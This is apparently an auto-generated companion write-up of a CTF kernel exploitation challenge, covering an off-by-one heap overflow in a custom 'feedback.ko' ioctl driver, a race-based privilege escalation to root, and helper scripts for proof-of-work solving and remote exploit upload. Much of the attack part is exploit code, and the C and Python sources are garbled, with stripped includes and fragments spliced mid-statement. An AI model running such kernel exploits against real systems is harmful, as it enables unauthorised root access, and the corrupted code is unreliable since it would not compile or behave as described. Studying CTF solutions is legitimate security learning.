# writeups

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-690A573EF7F512F2`
> Repository: umair-aziz025/CTF_WRITEUPS
> Original path: Ramadan CTF 2026/writeups/feedback_writeup.md
> Source: https://github.com/umair-aziz025/CTF_WRITEUPS/blob/6146a7dc24011d0b95b3d937eafbe2cd343c24d8/Ramadan%20CTF%202026/writeups/feedback_writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `heap_exploitation`
**Platform:** Ramadan CTF 2026
**Difficulty:** 

## Description

﻿# Feedback CTF: VulnByDefault CTF Challenge: Feedback (Student Feedback) Category: Pwn (Linux Kernel) Flag: <REDACTED_FLAG>

## Concept

The feedback.ko kernel module exposes an ioctl-based interface with three operations: FEEDBACK_ADD - allocate a feedback object FEEDBACK_DEL - free a feedback object FEEDBACK_GET - read back a feedback object The bug is a classic off-by-one heap overflow in the add handler: This lets us overflow exactly 1 byte past the end of any heap chunk we allocate. All objects live in the kmalloc-192 slab (size = 0xc0), making the overflow target predictable.

## Objective

Reproduce the documented solution for writeups and recover the flag.

## Prerequisites

- Save the embedded C source above as exploit.c Compile it to a local binary named exploit Google Colab notebook with GPU runtime enabled colab gpu.py pasted into a Colab code cell Compile command:

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1. Challenge Overview
- 1. Challenge Overview (command 2)
- 1. Challenge Overview (command 3)
- 2. Vulnerability Analysis

## Tools

python, file

## Phases

### analysis: 1. Challenge Overview

The challenge provides a remote Linux VM running a custom kernel module called feedback.ko. Connecting to the server requires solving a hashcash proof-of-work (32-bit SHA1 partial collision) before being granted a shell inside an unprivileged QEMU virtual machine. From there, the goal is to exploit a vulnerability in the kernel module to escalate privileges to root and read the flag from /dev/sda. Remote endpoint: On connect, the server sends a PoW challenge: After solving and submitting the sta

Documented artifact:
Host: ctf.vulnbydefault.com
Port:

### analysis: 1. Challenge Overview (command 2)

The challenge provides a remote Linux VM running a custom kernel module called feedback.ko. Connecting to the server requires solving a hashcash proof-of-work (32-bit SHA1 partial collision) before being granted a shell inside an unprivileged QEMU virtual machine. From there, the goal is to exploit a vulnerability in the kernel module to escalate privileges to root and read the flag from /dev/sda. Remote endpoint: On connect, the server sends a PoW challenge: After solving and submitting the sta

Documented artifact:
Send the output of: hashcash -mb32

### analysis: 1. Challenge Overview (command 3)

The challenge provides a remote Linux VM running a custom kernel module called feedback.ko. Connecting to the server requires solving a hashcash proof-of-work (32-bit SHA1 partial collision) before being granted a shell inside an unprivileged QEMU virtual machine. From there, the goal is to exploit a vulnerability in the kernel module to escalate privileges to root and read the flag from /dev/sda. Remote endpoint: On connect, the server sends a PoW challenge: After solving and submitting the sta

Documented artifact:
Saving 256 bits of non-creditable seed for next boot
Starting syslogd: OK
Starting klogd: OK
Running sysctl: OK
Starting network: OK
Starting crond: OK

-----------------------------
Welcome to Student Feedback
-----------------------------

~ $

### analysis: 2. Vulnerability Analysis

The feedback.ko kernel module exposes an ioctl-based interface with three operations: FEEDBACK_ADD - allocate a feedback object FEEDBACK_DEL - free a feedback object FEEDBACK_GET - read back a feedback object The bug is a classic off-by-one heap overflow in the add handler: This lets us overflow exactly 1 byte past the end of any heap chunk we allocate. All objects live in the kmalloc-192 slab (size = 0xc0), making the overflow target predictable.

```c
feedback = kmalloc(size, GFP_KERNEL);
copy_from_user(feedback, user_feedback, size + 1); // copies size+1 bytes into size-byte allocation
```

### analysis: Runtime Parameters (Tuples)

The exploit accepts timing parameters that control the race: Multiple tuples are tried to increase success probability:

```bash
/tmp/e
```

### analysis: Runtime Parameters (Tuples) (command 2)

The exploit accepts timing parameters that control the race: Multiple tuples are tried to increase success probability:

Documented artifact:
0x04 220 10 900 3 2000 6 20   (primary)
0x04 220 6  900 3 2500 6 20
0x04 220 6  900 3 2000 6 20
0x04 220 8  900 3 2000 6 20

### exploitation: Embedded Exploit Source

Perform the documented Embedded Exploit Source step.

```c
#define _GNU_SOURCE
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 

struct request {
    uint64_t id;
    uint64_t size;
    void *name;
    void *feedback;
};

#define FEEDBACK_ADD _IOWR('s', 0, struct request)
#define FEEDBACK_DEL _IOWR('s', 1, struct request)
#define FEEDBACK_GET _IOWR('s', 2, struct request)

static const uint64_t CHUNK_SZ = 0xc0;
static const unsigned char EDGE_MARK = 0x04;
static int g_fd = -1;

static void pin_cpu(int cpu) {
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(cpu, &set);
    (void)sched_setaffinity(0, sizeof(set), &set);
}

static int xio(unsigned long cmd, struct request *req) {
    int ret = ioctl(g_fd, cmd, req);
    return (ret = 0) {
        *b = buf[0];
    }
    free(buf);
    return ret;
}

static int find_edge_and_clean(int *out_a, int *out_v, int max_ids) {
    unsigned char expected[5000];
    unsigned char active[5000];
    memset(expected, 0, sizeof(expected));
    memset(active, 0, sizeof(active));

    int a = -1, v = -1, max_used = -1;
    for (int i = 1; i = 0) {
        dup2(dn, 1);
        dup2(dn, 2);
        close(dn);
    }
    execl("/bin/busybox", "busybox", "ping", "127.0.0.1", NULL);
    _exit(127);
}

static int controller_main(void) {
    pin_cpu(0);

    int fd = -1;
    int delay_ms = 8;
    int nping = 220;
    int spawn_us = 900;
    int waves = 6;
    int wave_gap_ms = 20;
    const char *s;

    s = getenv("CTL_FD");
    if (!s) {
        return 1;
    }
    fd = atoi(s);

    s = getenv("CTL_DELAY");
    if (s) {
        delay_ms = atoi(s);
    }
    s = getenv("PINGN");
    if (s) {
        nping = atoi(s);
    }
    s = getenv("SPAWN_US");
    if (s) {
        spawn_us = atoi(s);
    }
    s = getenv("WAVES");
    if (s) {
        waves = atoi(s);
    }
    s = getenv("WAVEGAP");
    if (s) {
        wave_gap_m
```

### exploitation: Google Colab CUDA Solver (`colab gpu.py`)

This script is meant to run entirely in a Google Colab cell. It: 1. Asks the user to paste the PoW challenge line from the server 2. Compiles a CUDA solver with nvcc 3. Runs it on the Colab GPU 4. Outputs the solved stamp for copy-paste back to the local terminal

**Expected:** #!/usr/bin/env python3
"""
=================================================================
 STANDALONE CUDA HASHCASH POW SOLVER FOR GOOGLE COLAB
=================================================================
This script asks you to enter the POW challenge from the server,
then compiles and runs a GPU-accelerated solver.

USAGE IN GOOGLE COLAB:
1. Run this entire script in a code cell
2. When prompted, paste the POW challenge line from server
   Example: hashcash -mb26 1fe36e63f5f0cdfd
3. Copy the output stamp and paste it back to your local terminal

=================================================================
"""
import subprocess
import re
import sys

# ==========================================
# STEP 1: Get POW Challenge from User
# ==========================================
print("=" * 70)
print("  CUDA HASHCASH POW SOLVER - Google Colab Edition")
print("=" * 70)
print()
print("Paste the POW challenge line from the server below:")
print("   Example: hashcash -mb26 1fe36e

### exploitation: 5. Remote Solver Script (`remote_manual_pow.py`)

This is the script used during the solve. It: 1. Asks the user to enter the port number (changes each session) 2. Displays the PoW challenge for the user to copy to Google Colab 3. Waits for the user to paste the solved stamp back It then connects, uploads the compiled exploit via base64, runs multiple parameter tuples, and checks for the flag.

```python
import base64
import os
import re
import select
import socket
import sys
import textwrap
import time

PROMPTS = [b"~ $ ", b"/ # ", b"# "]
FLAG_RE = re.compile(rb"VBD\{[^}\r\n]+\}")

def has_prompt(buf: bytes) -> bool:
    return any(p in buf for p in PROMPTS)

def recv_until(sock: socket.socket, timeout: float, *, want_prompt=False):
    deadline = time.time() + timeout
    buf = b""
    while time.time() >> Solve this in Google Colab, then paste the stamp below  /tmp/e.b64  /tmp/e && chmod +x /tmp/e && rm -f /tmp/e.b64")
    out2, state2 = recv_until(sock, 60, want_prompt=True)
    return out + out2, state2

def attempt_on_connection(sock: socket.socket, tuples, max_attempts: int):
    all_out = b""
    for i in range(max_attempts):
        tpl = tuples[i % len(tuples)]
        cmd = f"/tmp/e {tpl}"
        print(f"[try] attempt={i+1} cmd={cmd}")
        send_line(sock, cmd)
        out, state = recv_until(sock, 40, want_prompt=True)
        all_out += out

        m = FLAG_RE.search(all_out)
        if m:
            return all_out, "flag", m.group(0).decode(errors="ignore")

        if state in ("panic", "eof", "busy", "pow_wrong"):
            return all_out, state, ""

        if state == "timeout":
            return all_out, "timeout", ""

    return all_out, "attempts_done", ""

def main():
    host = "ctf.vulnbydefault.com"
    bin_path = "exploit"

    port_str = input("Enter port number: ").strip()
    if not port_str:
        print("port is required")
        return 1
    port = int(port_str)

    tuples = [
        "0x04 220 10 900 3 2000 6 20",
        "0x04 220 6 900 3 2500 6 20",
        "0x04 220 6 900 3 2000 6 20",
        "0x04 220 8 900 3 2000 6 20",
    ]

    if not os.path.exists(bin_path):
        print(f"binary not found: {bin_path}")
        return 1

    print(f"[conn] connecting to {host}:{port}")
    sock = None
    try:
        sock, boot = connect_and_pow(host, port)
        m0 = FLAG_RE.search(boot)
        if m0:
            print(m0.group(0).decode(errors="ignore"))
            return 0

        up_out, up_state = upload_exploit(sock, bin_path)
        m1 = FLAG_RE.search(up_out)
```

### analysis: Prerequisites

Save the embedded C source above as exploit.c Compile it to a local binary named exploit Google Colab notebook with GPU runtime enabled colab gpu.py pasted into a Colab code cell Compile command:

```bash
gcc -O2 -o exploit exploit.c
```

### exploitation: Step 1: Start the Remote Solver

Perform the documented Step 1: Start the Remote Solver step.

```bash
cd feedback/
python3 remote_manual_pow.py
```

**Expected:** Enter port number: 12625
[conn] connecting to ctf.vulnbydefault.com:12625
[pow] bits=32 resource=avvDFOzS64YNPLqO
[pow] challenge: Send the output of: hashcash -mb32 avvDFOzS64YNPLqO

>>> Solve this in Google Colab, then paste the stamp below <<<

Stamp:

### exploitation: Step 2: Solve PoW in Google Colab

Run the Colab cell. When prompted, paste the challenge: The GPU solver finds the stamp in seconds:

**Expected:** POW Challenge: hashcash -mb32 avvDFOzS64YNPLqO
...
[SUCCESS] 1:32:260305:avvDFOzS64YNPLqO::gX9574:880dd763

## Lessons Learned

- FLAG VBD{...} - exploit succeeded, flag captured
- timeout - exploit missed the race window
- remote busy (qemu lock) - another QEMU instance holds the lock
- panic - kernel crash during the exploit attempt

## Source

- Repository: `umair-aziz025/CTF_WRITEUPS`
- Path: `Ramadan CTF 2026/writeups/feedback_writeup.md`
- Commit: `6146a7dc24011d0b95b3d937eafbe2cd343c24d8`
- URL: https://github.com/umair-aziz025/CTF_WRITEUPS/blob/6146a7dc24011d0b95b3d937eafbe2cd343c24d8/Ramadan%20CTF%202026/writeups/feedback_writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
